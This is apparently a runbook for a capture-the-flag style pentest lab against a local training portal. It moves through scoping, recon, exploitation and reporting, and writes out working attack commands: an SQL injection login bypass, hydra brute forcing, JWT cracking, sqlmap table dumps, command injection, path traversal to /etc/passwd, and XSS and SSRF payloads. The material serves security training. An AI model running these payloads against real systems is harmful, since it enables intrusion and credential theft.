# NULL//VOID — web app pentest engagement runbook

Treat this like a real engagement: **Null & Void Labs** hired you to test their portal at
`http://localhost:8080`. Scope = that host only. Goal = find vulnerabilities, prove impact,
write a report. Work the phases in order; paste findings into `REPORT-sample.md` as you go.

> All commands assume Kali (WSL). Start the target first: `~/neon-breach/start.sh` (or `start.sh hard`).

---

## Phase 0 — Scope & rules of engagement
- **In scope:** `http://127.0.0.1:8080` (the Null & Void portal).
- **Out of scope:** anything else; no DoS; no destructive payloads.
- **Record everything:** every command, request and response is evidence. `script engagement.log`
  at the start captures your whole terminal session.

```bash
mkdir -p ~/engagement && cd ~/engagement
script -f engagement.log          # records this terminal; type 'exit' to stop
export T=http://127.0.0.1:8080
```

## Phase 1 — Recon & fingerprinting
Find out what you're dealing with before touching anything.
```bash
# what's listening / service version
nmap -sV -p 8080 127.0.0.1

# tech stack + headers
whatweb $T
curl -sI $T                       # response headers (Server, cookies, CSP?)

# content discovery (find pages nobody linked)
ffuf -u $T/FUZZ -w ~/neon-breach/wordlists/paths.txt -mc 200,301,302,403
# bigger wordlist if installed:
# ffuf -u $T/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403

# the obvious recon files
curl -s $T/robots.txt ; curl -s $T/.env
```

## Phase 2 — Map the app (attack surface)
Click through every page in the browser with **Burp Suite** proxying (or just dev-tools Network).
Write down every **input**: URL params, form fields, cookies, file uploads, API calls.
```bash
# spider the links quickly
curl -s $T/ $T/blog $T/login | grep -oE 'href="[^"]+"' | sort -u
# read page source for comments / leaked hints
curl -s $T/login | grep -i -E '<!--|comment|todo|test'
```
Key inputs you'll find: `login` form, `/search?q=`, `/profile?id=`, `/download?file=`,
`/blog/:id/comment`, the `session` cookie (a JWT). In hard mode also `/tools`, `/import`,
`/upload`, `/api/lookup`.

## Phase 3 — Exploitation (per class)
Confirm each with a request, then capture the flag as proof-of-exploitation.

**Authentication**
```bash
# SQLi login bypass
curl -s --data-urlencode "username=admin' -- " -d 'password=x' $T/login | grep -o 'NEON{[^}]*}'
# weak creds (easy) / brute force (both)
hydra -l k.tanaka -P ~/neon-breach/wordlists/passwords.txt 127.0.0.1 -s 8080 \
  http-post-form "/login:username=^USER^&password=^PASS^:F=ACCESS DENIED"
```

**Session / JWT**
```bash
# decode your cookie
python3 -c "import base64,sys;print(base64.urlsafe_b64decode(sys.argv[1]+'=='))" <payload-part>
# crack the secret (hard mode)
hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt
# forge role=admin with the secret, then hit /admin
```

**Injection**
```bash
# SQLi (error-based, easy) / blind (hard)
sqlmap -u "$T/login" --data "username=a&password=b" -p username --batch
sqlmap -u "$T/api/lookup?handle=x" -p handle --technique=B --batch --dump -T users
# command injection (hard)
curl -s -G "$T/tools/net" --data-urlencode "host=127.0.0.1; id"
```

**Access control**
```bash
curl -s -b cookies "$T/profile?id=1"                 # IDOR
curl -s "$T/download?file=../../../../etc/passwd"     # path traversal
curl -s --data 'username=x&password=x&role=admin' $T/register   # mass assignment (hard)
```

**Client-side / server-side**
```bash
# XSS: confirm in a browser (payload must execute)
#   /search?q=<svg onload=alert(1)>      (reflected / filter bypass)
#   comment: <img src=x onerror=alert(1)>  (stored)
# SSRF (hard)
curl -s "$T/api/import?url=http://127.0.0.1:9099/metrics"
# malicious upload (hard): upload an .svg with onload, open the /uploads/ URL
```

## Phase 4 — Post-exploitation (prove impact)
Don't stop at "it popped" — show what it gets you.
- SQLi/JWT/mass-assignment → **admin** → dump every user's plaintext password (`/admin`).
- Command injection → `id`, `/etc/passwd`, read the app's secrets → potential root (user is in `sudo`).
- SSRF → reach internal services; in cloud, the metadata endpoint → credentials.
- Stored XSS → steal an admin session cookie.
Capture screenshots / command output as evidence for each.

## Phase 5 — Report
For every finding record: **title, severity (CVSS), affected URL, description, steps to
reproduce, impact, remediation, evidence.** Rank by severity. Use `REPORT-sample.md` as the
template — it's already filled in with these findings as a worked example.

Severity rule of thumb:
- **Critical:** RCE (command injection), auth bypass to admin (SQLi, JWT, mass assignment).
- **High:** SSRF, stored XSS, path traversal, exposed secrets.
- **Medium:** IDOR, reflected XSS, weak/default creds, user enumeration.
- **Low:** verbose errors, missing security headers.

---

### One-glance tool map
| Task | Tool |
|------|------|
| Port/service scan | `nmap` |
| Tech fingerprint | `whatweb`, `curl -I` |
| Content discovery | `ffuf`, `dirb`, `gobuster` |
| Intercept/replay/tamper | **Burp Suite** |
| SQL injection | `sqlmap` (manual with `curl`) |
| Password brute force | `hydra` |
| JWT crack | `hashcat -m 16500`, `jwt_tool` |
| Everything else | `curl`, browser dev tools |
